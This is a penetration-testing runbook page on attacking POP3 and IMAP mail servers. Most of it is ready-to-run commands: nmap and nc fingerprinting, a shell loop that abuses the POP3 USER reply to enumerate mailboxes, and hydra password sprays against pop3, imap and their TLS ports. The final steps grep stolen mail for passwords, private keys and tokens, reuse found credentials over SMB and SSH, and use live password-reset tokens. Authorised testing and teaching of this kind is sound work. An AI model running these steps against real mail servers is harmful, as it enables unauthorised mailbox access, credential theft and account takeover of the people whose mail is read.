> **Purpose:** POP3 and IMAP are the read side of the mail server. When SMTP gives you a username list, these two services turn it into mailbox access — and a mailbox is where password resets, invoices, VPN configs and internal credentials actually live. POP3 is a simple mailbox with a `USER` oracle; IMAP is a tagged command protocol with folders and server-side search. One page, because you meet them together on 110/143 and their TLS ports 995/993.

## Detect POP3 and IMAP

### Step 01 — Fingerprint the mail stores

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -sV -p110,143,993,995 <TARGET_IP>
nmap -p110 --script pop3-capabilities <TARGET_IP>
nmap -p143 --script imap-capabilities <TARGET_IP>
nc -nv <TARGET_IP> 110
nc -nv <TARGET_IP> 143
```

**Look for:** `+OK` on 110 and `* OK` on 143, plus the `CAPA`/`CAPABILITY` feature list.
**Decision:** plaintext ports open → Step 02. Only 993/995 → use the TLS forms in Step 07.
**Next:** Step 02.
**Common mistake:** treating a TLS-only server as closed because 110/143 refuse. Try 995/993 with `openssl s_client`.
**Evidence:** the banner, version, and capability list for each port.

## Anonymous access

### Step 02 — Test the POP3 user oracle

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
telnet <TARGET_IP> 110
```

```text
CAPA
USER <USERNAME>
USER this-user-cannot-exist
QUIT
```

```bash
for u in $(cat <USERLIST>); do printf 'USER %s\r\nQUIT\r\n' "$u" | nc -w 3 <TARGET_IP> 110 | sed -n '2p' | grep -q '^+OK' && echo "[+] valid: $u"; done
```

**Look for:** `+OK` for an existing mailbox and `-ERR` for a missing one, and whether `CAPA` advertises `USER`.
**Decision:** a reliable oracle → Step 06 (spray). Every name returns `+OK` → the server hides the answer; move to Step 03 with known accounts.
**Next:** Step 03 or Step 06.
**Common mistake:** sending `PASS` before the `USER` reply. POP3 is line-synchronised; wait for `+OK` first.
**Evidence:** the response for one known-good and one known-bad mailbox.

### Step 03 — Read a POP3 mailbox

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
telnet <TARGET_IP> 110
```

```text
USER <USERNAME>
PASS <PASSWORD>
STAT
LIST
UIDL
RETR 1
TOP 1 10
QUIT
```

**Look for:** a message count from `STAT`, message sizes from `LIST`, and content from `RETR`.
**Decision:** login works → read the mailbox and go to Step 08. `-ERR authentication failed` → the credential is wrong; try Step 06.
**Next:** Step 08.
**Common mistake:** using `DELE` while triaging. It marks messages for deletion and `QUIT` commits it; use `RSET` if you did.
**Evidence:** `STAT` output, the message list, and the extracted content.

### Step 04 — Read an IMAP mailbox

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
telnet <TARGET_IP> 143
```

```text
a0 CAPABILITY
a1 LOGIN <USERNAME> <PASSWORD>
a2 LIST "" "*"
a3 EXAMINE INBOX
a4 FETCH 1 BODY.PEEK[]
a5 FETCH 1 BODY[HEADER.FIELDS (SUBJECT FROM DATE)]
a6 LOGOUT
```

**Look for:** `a1 OK` on login, the folder list from `LIST`, and message content from `FETCH`.
**Decision:** login works → Step 05. `a1 NO` → wrong credential, or the account needs a domain suffix; try Step 06.
**Next:** Step 05.
**Common mistake:** forgetting the command tag. IMAP requires a unique tag on every line; without it the server answers `BAD`.
**Evidence:** the capability list, folder list, and fetched headers.

### Step 05 — Search the mailbox server-side

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
a0 SELECT INBOX
a1 SEARCH SUBJECT "password"
a2 SEARCH FROM "admin"
a3 SEARCH CHARSET UTF-8 TEXT "invoice"
a4 FETCH 2 BODY[TEXT]
a5 FETCH 2 BODY[HEADER.FIELDS (SUBJECT FROM DATE)]
a6 LOGOUT
```

**Look for:** password-reset mails, admin messages, invoices with account details, and attachments named like configs.
**Decision:** a credential appears → Step 08. Nothing useful → keep the mailbox as evidence and move on; do not delete mail.
**Next:** Step 08.
**Common mistake:** using `EXAMINE` and then trying to `STORE` flags. `EXAMINE` is read-only; `SELECT` is the read-write form.
**Evidence:** the search query and the matching message headers.

## Exploit

### Step 06 — Spray the mail accounts

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** read the domain password policy first (Passwords page). Use low thread counts; mail servers often lock accounts after a handful of failures.

```bash
hydra -L <USERLIST> -p 'Company01!' -f <TARGET_IP> pop3
hydra -l <USERNAME> -P <WORDLIST> <TARGET_IP> pop3
hydra -L <USERLIST> -P <WORDLIST> -t 4 <TARGET_IP> imap
hydra -L <USERLIST> -p 'Company01!' -f -s 995 -S <TARGET_IP> pop3
hydra -L <USERLIST> -p 'Company01!' -f -s 993 -S <TARGET_IP> imap
```

**Look for:** one valid pair and the difference between a bad password and a locked account.
**Decision:** a hit → Step 03 or Step 04. Lockout threshold is low → stop after one attempt per account.
**Next:** the matching read step.
**Common mistake:** running the full matrix at default threads. POP3/IMAP lockouts are quiet and fast.
**Evidence:** the policy respected, the attempt count, and the valid pair.

### Step 07 — Use TLS when the cleartext port is filtered

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
openssl s_client -connect <TARGET_IP>:995 -quiet
openssl s_client -starttls pop3 -connect <TARGET_IP>:110
openssl s_client -connect <TARGET_IP>:993 -quiet
openssl s_client -starttls imap -connect <TARGET_IP>:143
curl "pop3://<USERNAME>:<PASSWORD>@<TARGET_IP>/1"
curl --ssl-reqd "pop3://<USERNAME>:<PASSWORD>@<TARGET_IP>/1"
curl -k "imaps://<TARGET_IP>/INBOX" --user "<USERNAME>:<PASSWORD>"
```

**Look for:** a completed TLS handshake and the protocol banner inside the tunnel.
**Decision:** handshake works → run the read steps inside `openssl s_client`, or use the `curl` forms. Certificate error → `-k` for a lab self-signed cert; record the exception.
**Next:** Step 03 or Step 04.
**Common mistake:** pointing `curl pop3://` at port 995. The scheme and the port must agree; use `pop3s://` for implicit TLS.
**Evidence:** the TLS version, certificate subject, and successful login.

### Step 08 — Turn mail into access

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
grep -RIniE "password|passwd|vpn|ssh|api[_-]?key|token" mailbox/
grep -RIniE "BEGIN (RSA|OPENSSH) PRIVATE KEY" mailbox/
nxc smb <TARGET_IP> -u <USERNAME> -p '<PASSWORD>'
ssh <USERNAME>@<TARGET_IP>
```

**Look for:** a plaintext credential, a private key, a VPN profile, or a password-reset link with a token.
**Decision:** a credential works elsewhere → move to that service. A reset token is live → use it before it expires. Nothing works → the mailbox is still evidence of access.
**Next:** the service the credential opened.
**Common mistake:** reporting mailbox access without proving it. Include the message header and the account you read.
**Evidence:** the message source, the credential (redacted), and the service it opened.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 110/143 open | Grab the banner (Step 01) | Assume anonymous mail access |
| `USER` answers | Enumerate mailboxes (Step 02) | Trust a catch-all reply |
| POP3 login works | Read with `RETR` (Step 03) | Delete messages |
| IMAP login works | Search server-side (Steps 04-05) | Fetch every message blindly |
| Only 993/995 open | TLS forms (Step 07) | Treat the service as closed |
| Credential in mail | Reuse it (Step 08) | Stop at "I read the mailbox" |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `-ERR [AUTH] Authentication failed` | Wrong password or auth disabled | Try the full address as the username |
| IMAP `BAD` on every command | Missing or reused tag | Give each command a unique tag |
| `USER` always `+OK` | Enumeration protection | Use known accounts from SMTP/LDAP |
| TLS handshake fails | Old cipher or wrong port | Try `-starttls` vs implicit TLS |
| Hydra locks accounts | Too many threads | `-t 1`, one password per account |

## Evidence

- The banner and capability list for POP3 and IMAP.
- The mailbox-enumeration result and the catch-all check.
- The account that authenticated and the protocol/port.
- The message headers and the credential or token found.
- The service the recovered credential opened.

## References

- `man curl`, `man hydra`, `openssl s_client -help`.
- RFC 1939 (POP3): <https://www.rfc-editor.org/rfc/rfc1939>
- RFC 3501 (IMAP4rev1): <https://www.rfc-editor.org/rfc/rfc3501>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the local `curl`, `hydra`, `openssl` and `telnet` behaviour. No mail store was contacted, so every step is **Documented**. Mailbox enumeration and lockout behaviour are server specific; TLS steps depend on the certificate and cipher policy.
